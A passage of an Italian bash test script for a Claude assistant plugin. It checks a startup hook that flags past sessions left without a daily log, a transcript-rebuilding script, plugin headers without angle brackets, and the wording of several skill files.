cp "$PD/aaa-ieri.jsonl" "$PD/ccc-corrente.jsonl"; touch -t "$(fa 1 %Y%m%d)1300" "$PD/ccc-corrente.jsonl"
H=$(printf '{"cwd":"%s","source":"startup","session_id":"ccc-corrente"}' "$V" | bash "$ROOT/hooks/session-orient.sh")
check "sessione di ieri senza log: segnalata con il comando per ricostruirla" 'printf "%s" "$H" | grep -q "Sessione del $IERI chiusa senza «chiudi sessione»" && printf "%s" "$H" | grep -q "aaa-ieri.jsonl"'
check "sessione corrente esclusa" '! printf "%s" "$H" | grep -q "ccc-corrente.jsonl"'
check "sessione più vecchia di sette giorni ignorata" '! printf "%s" "$H" | grep -q "bbb-vecchia"'
echo "log" > "$V/_Claude/sessioni/$IERI.md"
H=$(printf '{"cwd":"%s","source":"startup","session_id":"ccc-corrente"}' "$V" | bash "$ROOT/hooks/session-orient.sh")
check "con il log del giorno: nessuna segnalazione" '! printf "%s" "$H" | grep -q "chiusa senza"'
rm "$V/_Claude/sessioni/$IERI.md"
TR=$(python3 "$ROOT/scripts/trascrizione.py" "$PD/aaa-ieri.jsonl" --giorno "$IERI")
check "trascrizione leggibile: utente, Claude e strumenti, senza avvisi di sistema" 'printf "%s" "$TR" | grep -q "Utente: prepara la nota sul bando" && printf "%s" "$TR" | grep -q "Claude: Nota scritta" && printf "%s" "$TR" | grep -q "strumento: Write" && ! printf "%s" "$TR" | grep -q "interno"'
check "trascrizione filtrata per giorno" '[ -z "$(python3 "$ROOT/scripts/trascrizione.py" "$PD/aaa-ieri.jsonl" --giorno "$VECCHIO")" ]'
check "permesso per lo script di ricostruzione" 'grep -q "trascrizione.py" "$P"'
# 0.7.1: il log che i giri automatici creano ogni giorno non copre una sessione; una sessione di più giorni conta per ognuno.
printf '\n## 07:00 — giro automatico daily-digest (40 s)\n\nBriefing scritto.\n' > "$V/_Claude/sessioni/$IERI.md"
H=$(printf '{"cwd":"%s","source":"startup","session_id":"ccc-corrente"}' "$V" | bash "$ROOT/hooks/session-orient.sh")
check "log di ieri con i soli giri automatici: la sessione resta segnalata" 'printf "%s" "$H" | grep -q "Sessione del $IERI chiusa senza «chiudi sessione»"'
printf '\n## Sessione\n\nNota sul bando scritta.\n' >> "$V/_Claude/sessioni/$IERI.md"
H=$(printf '{"cwd":"%s","source":"startup","session_id":"ccc-corrente"}' "$V" | bash "$ROOT/hooks/session-orient.sh")
check "log di ieri con una sessione oltre ai giri: niente segnalazione" '! printf "%s" "$H" | grep -q "Sessione del $IERI"'
rm "$V/_Claude/sessioni/$IERI.md"
G3=$(fa 3 %F); G2=$(fa 2 %F)
printf '%s\n' '{"type":"user","timestamp":"'"$G3"'T10:00:00Z","message":{"content":"riprendiamo il ricorso"}}' '{"type":"assistant","timestamp":"'"$G2"'T10:00:00Z","message":{"content":[{"type":"text","text":"Ripreso il giorno dopo."}]}}' > "$PD/ddd-lunga.jsonl"
touch -t "$(fa 2 %Y%m%d)1200" "$PD/ddd-lunga.jsonl"
printf '\n## Sessione\n\nRicorso, seconda parte.\n' > "$V/_Claude/sessioni/$G2.md"
H=$(printf '{"cwd":"%s","source":"startup","session_id":"ccc-corrente"}' "$V" | bash "$ROOT/hooks/session-orient.sh")
check "sessione lunga due giorni, log solo dell'ultimo: segnalato il primo giorno" 'printf "%s" "$H" | grep -q "Sessione del $G3 chiusa senza.*--giorno $G3" && ! printf "%s" "$H" | grep -q "Sessione del $G2"'
rm "$V/_Claude/sessioni/$G2.md"
printf '%s\n' '{"type":"user","timestamp":"'"$G2"'T07:00:00Z","message":{"content":"[Giro automatico di Metis, senza nessuno davanti allo schermo. Scrivi in italiano."}}' > "$PD/eee-giro.jsonl"
printf '%s\n' '{"type":"user","timestamp":"'"$G2"'T08:00:00Z","message":{"content":"[Messaggio del cliente dal bot Telegram. Scrivi in italiano."}}' > "$PD/fff-bot.jsonl"
touch -t "$(fa 2 %Y%m%d)1200" "$PD/eee-giro.jsonl" "$PD/fff-bot.jsonl"
H=$(printf '{"cwd":"%s","source":"startup","session_id":"ccc-corrente"}' "$V" | bash "$ROOT/hooks/session-orient.sh")
check "trascrizioni dei giri e del bot: non segnalate come sessioni senza log" '! printf "%s" "$H" | grep -q "eee-giro\|fff-bot"'
# 0.7.2 (segnalazioni di un utente): prove dei moduli, mese compattato, giorni con le sole risposte di Claude.
printf '%s\n' '{"type":"user","timestamp":"'"$G2"'T09:00:00Z","message":{"role":"user","content":"Rispondi solo: ok"}}' > "$PD/ggg-prova-modulo.jsonl"
touch -t "$(fa 2 %Y%m%d)1200" "$PD/ggg-prova-modulo.jsonl"
H=$(printf '{"cwd":"%s","source":"startup","session_id":"ccc-corrente"}' "$V" | bash "$ROOT/hooks/session-orient.sh")
check "trascrizione della prova di un modulo («Rispondi solo: ok»): non segnalata" '! printf "%s" "$H" | grep -q "ggg-prova-modulo"'
printf '%s\n' '{"type":"user","timestamp":"'"$G3"'T21:00:00Z","message":{"content":"rivedi il ricorso"}}' '{"type":"user","timestamp":"'"$G2"'T09:00:00Z","message":{"content":[{"type":"tool_result","content":"esito"}]}}' '{"type":"assistant","timestamp":"'"$G2"'T09:00:05Z","message":{"content":[{"type":"text","text":"Finito."}]}}' > "$PD/hhh-notte.jsonl"
touch -t "$(fa 2 %Y%m%d)1200" "$PD/hhh-notte.jsonl"
printf '\n## Sessione\n\nRicorso rivisto.\n' > "$V/_Claude/sessioni/$G3.md"
H=$(printf '{"cwd":"%s","source":"startup","session_id":"ccc-corrente"}' "$V" | bash "$ROOT/hooks/session-orient.sh")
check "giorno con le sole risposte di Claude e i risultati degli strumenti: non segnalato" '! printf "%s" "$H" | grep -q "hhh-notte"'
rm -f "$V/_Claude/sessioni/$G3.md" "$PD/hhh-notte.jsonl"
mkdir -p "$V/_Claude/sessioni/archivio"; A="$V/_Claude/sessioni/archivio/${G3:0:7}.md"
printf '# Sessioni\n\n## %s\n\n### 07:00 — giro automatico daily-digest\n\nBriefing.\n\n### Sessione\n\nRicorso, prima parte.\n' "$G3" > "$A"
H=$(printf '{"cwd":"%s","source":"startup","session_id":"ccc-corrente"}' "$V" | bash "$ROOT/hooks/session-orient.sh")
check "mese compattato: il giorno raccontato nell'archivio non è segnalato" '! printf "%s" "$H" | grep -q "Sessione del $G3"'
printf '# Sessioni\n\n## %s\n\n### 07:00 — giro automatico daily-digest\n\nBriefing.\n\n## altro giorno\n\nAltro.\n' "$G3" > "$A"
H=$(printf '{"cwd":"%s","source":"startup","session_id":"ccc-corrente"}' "$V" | bash "$ROOT/hooks/session-orient.sh")
check "mese compattato con i soli giri per quel giorno: segnalato" 'printf "%s" "$H" | grep -q "Sessione del $G3"'
rm -f "$A" "$PD/ggg-prova-modulo.jsonl"
rm -f "$V/_Claude/sessioni/$G3.md" "$V/_Claude/sessioni/$G2.md" "$PD/ddd-lunga.jsonl" "$PD/eee-giro.jsonl" "$PD/fff-bot.jsonl"
# 0.7.2: trascrizione.py --giorno non stampa le righe di servizio (senza data) né le righe che non sono messaggi.
printf '%s\n' '{"type":"ai-title","message":{"content":[{"type":"text","text":"RIGA DI SERVIZIO"}]}}' '{"type":"api-request-blob","timestamp":"'"$IERI"'T09:00:01Z","message":{"content":"ALTRA RIGA DI SERVIZIO"}}' '{"type":"user","message":{"content":"MESSAGGIO SENZA DATA"}}' >> "$PD/aaa-ieri.jsonl"
TR=$(python3 "$ROOT/scripts/trascrizione.py" "$PD/aaa-ieri.jsonl" --giorno "$IERI")
check "trascrizione --giorno: niente righe di servizio né righe senza data" '! printf "%s" "$TR" | grep -q "SERVIZIO\|SENZA DATA" && printf "%s" "$TR" | grep -q "Utente: prepara la nota sul bando"'
TR=$(python3 "$ROOT/scripts/trascrizione.py" "$PD/aaa-ieri.jsonl")
check "trascrizione intera: le righe di servizio non escono come testi di Claude" '! printf "%s" "$TR" | grep -q "SERVIZIO"'
unset METIS_CLAUDE_PROJECTS

echo "8. Dotazione"
check "verifica-dotazione: sintassi e modulo sconosciuto segnalato" '! bash "$ROOT/scripts/verifica-dotazione.sh" inesistente >/dev/null'

echo "9. Intestazioni di skill, comandi e agenti"
# L'app di Claude rifiuta il plugin se un'intestazione contiene parentesi angolari («description cannot contain XML tags»).
ANGOLARI=$(python3 - "$ROOT" <<'PY2'
import pathlib, re, sys
root = pathlib.Path(sys.argv[1])
for f in sorted(p for d in ("skills", "commands", "agents") for p in (root / d).rglob("*.md")):
    t = f.read_text(encoding="utf-8")
    if not t.startswith("---\n"): continue
    for riga in t.split("\n---", 1)[0].splitlines()[1:]:
        r = re.sub(r":\s*>[-+]?\s*$", ":", riga)   # «description: >» è un blocco YAML, non una parentesi
        if "<" in r or ">" in r: print(f"{f.relative_to(root)}: {riga[:80]}")
PY2
)
[ -n "$ANGOLARI" ] && printf '%s\n' "$ANGOLARI" | sed 's/^/     /'
check "nessuna parentesi angolare nelle intestazioni (l'app rifiuterebbe il plugin)" '[ -z "$ANGOLARI" ]'

echo "10. Una cartella per lavoro: skill allineate alla regola di CLAUDE.md"
check "inbox-processor: un file ricevuto va nella _IN del lavoro, mai nella radice" 'grep "file ricevuto" "$ROOT/skills/inbox-processor/SKILL.md" | grep -q "_IN/" && grep "file ricevuto" "$ROOT/skills/inbox-processor/SKILL.md" | grep -q "nella radice della cartella dei progetti (o della cartella fonti) non va"'
check "installa: le cartelle dei lavori nascono al primo lavoro" 'grep -q "nascono al primo lavoro" "$ROOT/skills/installa/references/blocco-0-dotazione.md"'
check "archiviazione: la cartella su disco resta intera dov'è" 'grep -q "la cartella su disco resta dov.è" "$ROOT/skills/archiviazione/SKILL.md"'
check "Word da consegnare: nella _OUT del lavoro" 'grep -q "_OUT/YYYY-MM-DD" "$ROOT/skills/installa/references/moduli.md"'

echo "11. Istruzioni delle skill corrette nella 0.7.1"
check "installa: l'avvio non si scrive come impegno datato" 'grep -q "Il blocco 5, l.avvio, non è un impegno" "$ROOT/skills/installa/SKILL.md" && ! grep -qi "avvio.*palla:me" "$ROOT/skills/installa/SKILL.md"'
check "daily-digest: Telegram dalla configurazione, non dallo stato" 'grep -q "lo decide la configurazione, non lo stato di un lavoro" "$ROOT/skills/daily-digest/SKILL.md" && grep -q "metis_telegram.py configurato" "$ROOT/skills/daily-digest/SKILL.md"'
check "onboarding: voci rimandate senza caselle d'impegno" '! awk "/^## Da completare/{p=1;next} /^## /{p=0} p" "$ROOT/skills/onboarding/references/stato-onboarding.md" | grep -q "^- \[ \]"'

echo ""
echo "Esito: $PASS passati, $FAIL falliti"
[ "$FAIL" -eq 0 ]
